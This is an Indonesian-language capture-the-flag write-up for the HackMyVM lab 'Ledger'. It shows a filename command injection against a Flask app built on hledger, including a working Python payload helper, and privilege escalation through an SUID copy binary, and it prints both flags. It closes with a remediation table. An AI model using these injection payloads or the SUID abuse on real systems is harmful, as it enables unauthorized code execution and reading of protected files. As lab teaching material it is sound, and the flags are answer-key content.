# Ledger Write-up (Bahasa Indonesia)

| Kolom | Nilai |
| --- | --- |
| Platform | HackMyVM |
| Mesin | Ledger |
| Kesulitan | Easy |
| Layanan | `22/tcp` OpenSSH 10.0p2 Debian 13, `5000/tcp` Werkzeug 3.1.8 + Python 3.13.5 (hledger 1.32.3) |
| Kerentanan | Command injection pada nama file upload (CWE-78), path traversal saat menyimpan file (CWE-22), dan SUID copy utility `/usr/local/bin/ledger-archiver` (CWE-269, CWE-732), tanpa CVE |
| Tanggal | 2026-12-02 |

Port 5000 menjalankan aplikasi Flask bernama SimpleLedger yang membungkus CLI akuntansi `hledger 1.32.3`. Halamannya punya dua form: upload CSV dan laporan saldo. Nama file dari form upload disisipkan apa adanya ke string command yang dieksekusi dengan `subprocess.run(..., shell=True)`, jadi satu karakter `;` di nama file sudah cukup untuk menjalankan perintah sebagai `www-data`. Route laporan tidak punya masalah yang sama karena memakai arg list dan regex.

Dari `www-data`, `/etc/passwd` menunjukkan user `finance` dengan home bermode `700`. Journal, rules, dan crontab tidak menyimpan password. Jalur ke root datang dari `/usr/local/bin/ledger-archiver`, binary SUID yang menyalin file sumber ke file tujuan tanpa memeriksa path. Binary itu dipakai untuk menyalin `user.txt` milik `finance` dan `/root/root.txt` sebagai root.

Jalur ini tidak memakai CVE. Dua kesalahannya murni ada di kode aplikasi dan konfigurasi: string command yang dirakit dari input user, dan bit SUID yang tertinggal di utilitas copy.

```mermaid
flowchart LR
    A["5000/tcp<br/>Flask + hledger 1.32.3"] -->|"filename masuk shell=True"| B["RCE www-data"]
    B -->|"cat /etc/passwd"| C["finance, home 700"]
    B -->|"SUID copy utility"| D["/usr/local/bin/ledger-archiver"]
    D -->|"copy sebagai root"| E["user.txt + root.txt"]
```

## 1. Recon

Scan pertama dipakai untuk menemukan host yang hidup di jaringan lokal, jadi yang dicari hanya port yang paling mungkin terbuka:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ sudo nmap -Pn -n -p22 --open 192.168.1.0/24
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-02 11:03 +0700
Nmap scan report for 192.168.1.7
Host is up (0.0012s latency).

PORT   STATE SERVICE
22/tcp open  ssh

Nmap done: 256 IP addresses (256 hosts up) scanned in 2.47 seconds
```

Setiap flag punya tugas sendiri. `-Pn` mematikan host discovery, jadi nmap tetap memeriksa host yang tidak menjawab ping. Karena semua alamat dianggap hidup, sinyal yang sebenarnya adalah port 22 yang terbuka. `-n` melewati resolusi DNS supaya sapuan 256 alamat tidak lambat. `-p22` hanya memeriksa port 22, dan `--open` menyembunyikan port tertutup agar hasilnya singkat. `192.168.1.0/24` berarti 256 alamat di subnet yang sama.

Scan ini hanya membuktikan bahwa `192.168.1.7` hidup. Port lain belum terlihat, dan kebiasaan yang lebih aman adalah memindai seluruh port dengan `-p-`. Di mesin ini port 5000 baru muncul di scan berikutnya.

Scan service di host yang sudah ditemukan:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ nmap -sC -sV -T4 192.168.1.7
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-02 11:02 +0700
Nmap scan report for 192.168.1.7
Host is up (0.0053s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
5000/tcp open  http    Werkzeug httpd 3.1.8 (Python 3.13.5)
|_http-title: SimpleLedger \xE2\x80\x94 Internal Accounting
|_http-server-header: Werkzeug/3.1.8 Python/3.13.5
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

`-sC` menjalankan script NSE default, di sini `http-title` dan `http-server-header`. `-sV` menebak versi service, dan `-T4` menaikkan kecepatan scan untuk lab lokal. Versi `Werkzeug/3.1.8` adalah server development bawaan Flask, bukan nginx atau Apache. Aplikasi seperti ini biasanya kecil, hanya punya satu atau dua route, jadi halamannya lebih berharga daripada brute force direktori.

Port 22 belum berguna tanpa kredensial, jadi port 5000 adalah pintu masuk.

## 2. Recon web

Ambil halaman beserta header:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -i http://192.168.1.7:5000/
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.13.5
Date: Wed, 02 Dec 2026 04:05:12 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 6457
Connection: close
```

`-i` menampilkan header dan body. Header yang perlu dibaca adalah `Server` dan `Set-Cookie`. Di sini tidak ada `Set-Cookie`, jadi aplikasinya tidak memakai session dan tidak punya login.

Body 6457 byte terlalu panjang untuk dibaca di terminal, jadi simpan ke file lalu cari bagian pentingnya:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.7:5000/ -o page.html
┌──(nothspec㉿Nothspec)-[~]
└─$ grep -nE '<form|action=|name=|<!--' page.html
```

`-s` mematikan progress meter, `-o` menulis body ke `page.html`. Di `grep`, `-n` menampilkan nomor baris dan `-E` mengaktifkan regex, sehingga beberapa pola bisa digabung dengan `|`. Potongan yang relevan dari hasilnya:

```html
<!-- TODO: sanitize uploaded filename before passing it to the hledger import command -->
<form method="POST" action="/upload" enctype="multipart/form-data">
  <input type="file" name="csvfile" id="csvfile">
...
<form method="GET" action="/report">
  <input type="text" name="account" id="account" value="assets">
  <input type="text" name="filter" id="filter" placeholder="e.g. acct:bank">
```

Komentar TODO itu menyebut dua hal sekaligus: nama file upload dipakai di command `hledger import`, dan belum ada sanitasi. Artinya nama file yang kita kirim kemungkinan besar masuk ke command line. Footer halaman juga menyebut `hledger 1.32.3`, jadi program yang dijalankan di belakangnya sudah diketahui sebelum kita masuk.

<img src="image.png" alt="Halaman SimpleLedger di 192.168.1.7:5000 dengan form Import transactions dan Generate report" width="100%">

Sebelum menyerang, catat dulu perilaku normal route laporan:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -sG "http://192.168.1.7:5000/report" --data-urlencode "account=assets" --data-urlencode "filter=acct:bank" | sed -n '/<pre>/,/<\/pre>/p'
      <pre>            -1000.00  assets:bank
--------------------
            -1000.00
</pre>
```

`-G` memindahkan `--data-urlencode` menjadi query string GET. `--data-urlencode` meng-encode nilai dengan benar, misalnya `:` menjadi `%3A`, dan ini wajib dipakai supaya payload tidak dirusak oleh shell atau curl sendiri. Tanda `|` menyalurkan body curl ke `sed`. `sed -n '/<pre>/,/<\/pre>/p'` memakai rentang alamat: mulai baris yang cocok `/<pre>/` sampai baris yang cocok `/<\/pre>/`, lalu `p` mencetak rentang itu. `-n` mematikan cetak otomatis, jadi yang keluar hanya panel output, bukan seluruh CSS.

## 3. Injeksi lewat nama file

Form upload mengirim `multipart/form-data` ke `/upload` dengan field `csvfile`. Di curl, `-F "csvfile=@ledger.csv"` mengirim field itu, dan tanda `@` berarti isinya dibaca dari file di disk:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ printf 'date,description,amount,account\n2024-01-15,x,10.00,assets:bank\n' > ledger.csv
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -F "csvfile=@ledger.csv" http://192.168.1.7:5000/upload | sed -n '/<pre>/,/<\/pre>/p'
      <pre>Imported: ledger.csv
   __   __       __
  / /  / /__ ___/ /__ ____ ____
 / _ \/ / -_) _  / _ `/ -_) __/
/_//_/_/\__/\_,_/\_, /\__/_/
                /___/
-------------------------------------------------------------------------------
hledger 1.32.3, linux-x86_64
Usage: hledger CMD [OPTS] [-- ADDONCMDOPTS]
...
```

`printf` mencetak CSV contoh, dan `>` menulis outputnya ke `ledger.csv` alih-alih ke layar. Respons selalu diawali `Imported: <nama file>`, lalu output hledger. Dengan susunan argumen itu, hledger 1.32 tidak menjalankan `import` sama sekali dan malah mencetak daftar command. Flag yang benar untuk kasus ini adalah `--rules-file`; dengan flag itu hledger baru membaca rules dan mencoba melakukan import. Konsekuensinya, halaman terlihat wajar padahal proses import tidak pernah berjalan.

Untuk payload, curl kurang nyaman karena `;` adalah pemisah opsi milik `-F` sendiri. Python `requests` mengirim nama file apa adanya:

```python
import requests

CSV = b"date,description,amount,account\n2024-01-15,x,10.00,assets:bank\n"
requests.post("http://192.168.1.7:5000/upload",
              files={"csvfile": ("x.csv;id", CSV, "text/csv")})
```

Pada `files`, tiap field berisi tuple `(nama, isi, tipe)`: `x.csv;id` adalah nama yang dilihat server, `CSV` adalah isi file, dan `text/csv` adalah Content-Type. Isi CSV di sini hanya pengisi. Aplikasi menyimpannya, tetapi hledger tidak pernah membacanya karena proses import tidak berjalan.

Ekornya:

```
... OTHER (hledger-* addon commands found in PATH)

uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Kata "ekor" di sini berarti baris-baris terakhir dari isi `<pre>`, dan tiga titik di awal kutipan menandai bahwa puluhan baris sebelumnya dipotong. Urutan lengkap responsnya: `Imported: x.csv;id`, lalu dump help hledger, lalu baris `uid`. Penyebabnya, shell menjalankan bagian `hledger` lebih dulu sampai selesai, baru menjalankan `id` setelah `;`, dan keduanya menulis ke stdout yang sama. Kalau kamu hanya membaca baris-baris awal, memakai `head`, atau memotong output, baris `uid` tidak akan terlihat.

Penyebab semuanya ada di source aplikasi yang bisa dibaca sebagai `www-data`:

```python
save_path = os.path.join(UPLOAD_DIR, filename)
f.save(save_path)

cmd = f"hledger -f {JOURNAL} --rules {UPLOAD_DIR}/default.rules import {save_path} 2>&1"
result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=5)
output = result.stdout + result.stderr
```

Empat hal penting dari potongan itu:

- `shell=True` dengan f-string berarti nama file adalah bagian dari perintah shell, bukan data.
- `f.save(save_path)` dijalankan sebelum command, jadi file sudah ditulis lebih dulu.
- `timeout=5` membatasi setiap perintah. Perintah yang lebih lama dari lima detik dipotong, dan aplikasi mengembalikan pesan `Command ... timed out`.
- `2>&1` di akhir command menggabungkan stderr hledger ke stdout, dan aplikasi menjumlahkan `stdout` dengan `stderr`, jadi pesan error ikut tampil.

Percobaan pertama di sesi ini memakai `$(id).csv`, dan hasilnya terlihat gagal:

```
nama file: $(id).csv
```

File disimpan dulu dengan nama literal itu. Setelah itu shell mengganti `$(id)` di dalam argumen path, sehingga teks `uid=...` menjadi bagian nama file yang dicari hledger. Perintahnya tetap dieksekusi, tetapi hasilnya tidak pernah dicetak. Yang terlihat hanya `Imported: $(id).csv` dan kegagalan hledger. Karena itu `;id` dipakai di contoh sebelumnya: pemisah itu membuat perintah kedua berdiri sendiri, bukan menjadi bagian dari path.

Kenapa payload tidak boleh mengandung `/`:

`f.save(save_path)` memakai path hasil `os.path.join(UPLOAD_DIR, filename)`. Kalau payload berisi `/`, path itu menunjuk ke subdirektori yang belum ada, `open()` gagal, dan aplikasi mengembalikan HTTP 500. Contohnya `x.csv -f /etc/passwd` langsung 500, bukan error hledger. Solusinya, jangan tulis `/` di nama file, tetapi bentuk saat runtime:

```bash
c=$(pwd|cut -c1)
```

Tanda `|` menyalurkan stdout `pwd` menjadi stdin `cut`. `pwd` mengembalikan `/var/www/simpleledger`, dan `cut -c1` mengambil karakter pertama, yaitu `/`. Jadi `${c}etc${c}passwd` sama dengan `/etc/passwd`. Kurung kurawal wajib, karena `$cetc` akan dibaca shell sebagai satu nama variabel.

Bagian `1>hmv_out` membuang stdout hledger ke file di direktori aplikasi, yang bisa ditulis `www-data`. Tanda `>` mengalihkan stdout ke file, jadi dump help tidak menutupi output perintah kita.

Semua trik itu digabung dalam helper kecil:

```python
# upload.py
import re, sys, requests

BASE = "http://192.168.1.7:5000"
CSV = b"date,description,amount,account\n2024-01-15,x,10.00,assets:bank\n"

def run(cmd, pre="c=$(pwd|cut -c1);"):
    payload = "x.csv 1>hmv_out;" + pre + cmd.replace("/", "${c}")
    r = requests.post(BASE + "/upload",
                      files={"csvfile": (payload, CSV, "text/csv")},
                      timeout=30)
    m = re.search(r"<pre>(.*?)</pre>", r.text, re.S)
    print(m.group(1) if m else r.text)

run(sys.argv[1])
```

Baris `payload` menyusun nama file dari beberapa bagian: `x.csv` supaya `f.save()` berhasil, `1>hmv_out` untuk membuang stdout hledger, `;` untuk memisahkan perintah, `pre` untuk menyiapkan `c`, dan `cmd.replace("/", "${c}")` supaya setiap `/` di perintah diganti dengan variabel tadi. `files={"csvfile": (nama, isi, tipe)}` adalah bentuk multipart. `re.S` membuat `.` juga cocok dengan newline, jadi seluruh isi `<pre>` ikut tertangkap, dan `timeout=30` di sisi client mencegah script menggantung.

Helper dipakai untuk membaca file:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py 'id;cat /etc/passwd'
uid=33(www-data) gid=33(www-data) groups=33(www-data)
root:x:0:0:root:/root:/bin/bash
...
finance:x:1001:1001::/home/finance:/bin/bash
```

`;` memisahkan dua perintah dalam satu payload. `cat` mengikuti `id` di baris yang sama. Dari hasil itu ada satu user biasa bernama `finance`, dan home-nya bermode `700`, jadi belum bisa dibaca:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py 'ls -la /home'
total 12
drwxr-xr-x  3 root    root    4096 Sep  1 09:23 .
drwxr-xr-x 18 root    root    4096 Sep  1 06:35 ..
drwx------  2 finance finance 4096 Sep  1 09:12 finance
```

Route `/report` sendiri aman. Source-nya memakai arg list dan regex `fullmatch`:

```python
cmd = ["hledger", "-f", JOURNAL, "balance", account]
result = subprocess.run(cmd, shell=False, capture_output=True, text=True, timeout=5)
```

`shell=False` berarti `;`, `$()`, dan backtick tidak ditafsirkan. Regex-nya hanya menerima pola seperti `acct:bank` atau `depth:2`, dan menolak spasi, `/`, `;`, serta `$`. Percobaan `filter=acct:x;id` dijawab `Invalid query syntax`. Jadi jalur injeksi memang hanya di form upload.

## 4. Enumerasi lokal

Sebelum menyentuh SUID, cek jalur yang paling murah: kredensial dan sudo.

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py 'sudo -n -l 2>&1; ls -la /var/www/simpleledger/data'
sudo: a password is required
total 12
-rw-r--r-- 1 www-data www-data   299 Sep  1 07:13 company.journal
-rw-rw-r-- 1 www-data www-data     0 Sep  1 07:29 default.rules
-rw-r--r-- 1 www-data www-data     0 Dec  1 22:13 webshell.php
```

`;` memisahkan dua perintah di dalam satu payload. `sudo -n` berarti jangan minta password; kalau tetap diminta, akun ini tidak punya sudo tanpa password. `-l` menampilkan daftar izin sudo. `2>&1` menggabungkan stderr ke stdout, sehingga pesan penolakan sudo ikut tertangkap dan tampil di `<pre>`. `ls -la` memperlihatkan izin, pemilik, ukuran, dan waktu file. `default.rules` kosong, dan `webshell.php` juga kosong, jadi tidak ada yang bisa dipakai dari situ. Isi `company.journal` hanya transaksi contoh tanpa kredensial.

Berikutnya daftar binary SUID. Karena aplikasi memotong perintah setelah lima detik, `find /` bisa timeout, jadi pencarian diarahkan ke direktori yang biasanya menyimpan binary:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py 'find /usr/bin /usr/sbin /bin /sbin /usr/local -perm -4000 -type f 2>/dev/null'
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/mount
/usr/bin/chfn
/usr/bin/umount
/usr/bin/su
/usr/local/bin/ledger-archiver
```

`-perm -4000` mencari file dengan bit setuid, `-type f` melewati direktori, dan `2>/dev/null` membuang error izin dari direktori yang tidak bisa dibaca. Sebagian besar daftar itu bawaan Debian. Yang menonjol hanya `/usr/local/bin/ledger-archiver`, karena binary buatan sendiri di `/usr/local/bin` jarang diberi SUID.

## 5. SUID ledger-archiver

Kenali file-nya dulu:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py 'ls -la /usr/local/bin/ledger-archiver; file /usr/local/bin/ledger-archiver'
-rwsr-xr-x 1 root root 16320 Sep  1 09:02 /usr/local/bin/ledger-archiver
/usr/local/bin/ledger-archiver: setuid ELF 64-bit LSB pie executable, x86-64, ... not stripped
```

`;` menjalankan dua perintah berurutan. `ls -la` menunjukkan izin, pemilik, ukuran, dan waktu. Huruf `s` di `-rwsr-xr-x` adalah bit setuid. Saat dijalankan, prosesnya memakai effective uid root walaupun pemanggilnya `www-data`. `file` membaca magic bytes untuk menebak tipe file, dan hasilnya menyebut `setuid`, `ELF 64-bit`, serta `not stripped`. Binary yang tidak di-strip menyisakan nama fungsi dan string, jadi isinya lebih mudah dibaca.

File-nya tidak di-strip, jadi string di dalamnya masih terbaca:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py 'strings -n 5 /usr/local/bin/ledger-archiver | head -20'
Usage: %s <source-file> <destination-file>
Archive a ledger file into the protected backup store.
open source
open destination
write
Archived %s -> %s
```

`strings -n 5` menampilkan rangkaian karakter minimal lima huruf. Tanda `|` menyalurkan hasilnya ke `head -20`, yang mencetak 20 baris pertama supaya output tidak penuh. Pesan `Usage` menjelaskan pemakaiannya: binary menerima file sumber dan file tujuan. Pesan `open source`, `open destination`, dan `write` menunjukkan isinya hanya membuka dua file lalu menyalin isinya.

Path flag tidak muncul dari binary. Sumbernya dari enumerasi sebelumnya: `/etc/passwd` memberi home `finance` di `/home/finance`, lalu diasumsikan lokasi standar `user.txt` di home user dan `root.txt` di `/root`, sama seperti dua write-up lain di repo ini. Percobaan `cat /home/finance/user.txt` sebagai `www-data` dijawab `Permission denied`, jadi isinya belum bisa dibaca. Binary SUID dipakai untuk membuka path itu dengan hak root, dan salinan yang berisi flag sekaligus memastikan asumsinya benar. Kalau path salah, `ledger-archiver` gagal membuka sumber dan tidak menghasilkan apa pun.

Tidak ada validasi path. Sumbernya bisa file apa pun, tujuannya juga. Karena binary berjalan sebagai root, keduanya dibuka dengan hak root:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py '/usr/local/bin/ledger-archiver /home/finance/user.txt /tmp/uf.txt; ls -la /tmp/uf.txt; cat /tmp/uf.txt'
Archived /home/finance/user.txt -> /tmp/uf.txt
-rw-r--r-- 1 root www-data 43 Dec  2 00:21 /tmp/uf.txt
HMV{user-8b04d5e3775d298e78455efc5ca404d5}
```

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py '/usr/local/bin/ledger-archiver /root/root.txt /tmp/rf.txt; cat /tmp/rf.txt'
Archived /root/root.txt -> /tmp/rf.txt
HMV{root-9726255eec083aa56dc0449a21b33190}
```

`;` memisahkan tiga perintah: menyalin, memeriksa izin salinan, lalu membaca salinan. Salinan `user.txt` tercatat `-rw-r--r--` milik root dengan grup `www-data`, jadi `www-data` bisa membacanya. Binary yang sama juga membuka file tujuan dengan `write` sebagai root, jadi sisi tulisnya sama berbahayanya; di sini hanya sisi baca yang dipakai.

Kalau ingin merapikan, file salinan di `/tmp` dimiliki root sehingga tidak bisa dihapus `www-data`. Hapus sebagai root. File sementara lain yang dibuat helper (`hmv_out` dan file payload di `data/`) bisa dihapus lewat channel yang sama sebagai `www-data`.

## 6. Flags

| Flag | Path | Catatan |
| --- | --- | --- |
| User | `/home/finance/user.txt` | home `finance` bermode `700`, dibaca lewat SUID `ledger-archiver` |
| Root | `/root/root.txt` | hanya root yang bisa membacanya, diambil dengan binary yang sama |

## 7. Apa yang salah, dan cara memperbaikinya

| # | Temuan | Dampak | Perbaikan |
| --- | --- | --- | --- |
| 1 | Nama file upload disisipkan ke string command dengan `shell=True` | Eksekusi perintah sebagai `www-data` | Jalankan hledger dengan arg list dan `shell=False`; nama simpan dibuat server, bukan dari client |
| 2 | `os.path.join(UPLOAD_DIR, filename)` dipakai tanpa validasi | Tulis file sembarang sebagai `www-data`, dan payload dengan `/` memunculkan 500 | Pakai `secure_filename` dan nama acak, tolak `/` dan `..` |
| 3 | `/usr/local/bin/ledger-archiver` ber-SUID root tanpa validasi path | Baca dan tulis file root | Cabut bit SUID. Kalau memang perlu, batasi direktori sumber dan tujuan |
| 4 | Tidak ada autentikasi di console | Siapa pun di jaringan bisa memakai form upload dan report | Tambahkan login dan otorisasi sebelum fitur import |
| 5 | Werkzeug development server dipakai di port 5000 | Bukan server produksi, dan riskan kalau debug diaktifkan | Jalankan di belakang gunicorn atau uwsgi, matikan debug |

Inti mesin ini ada di satu baris aplikasi yang merakit command dari input user, ditambah satu bit SUID yang tertinggal di utilitas copy. Keduanya tidak punya nomor CVE, hanya kesalahan yang bisa dihindari dengan arg list dan audit SUID.
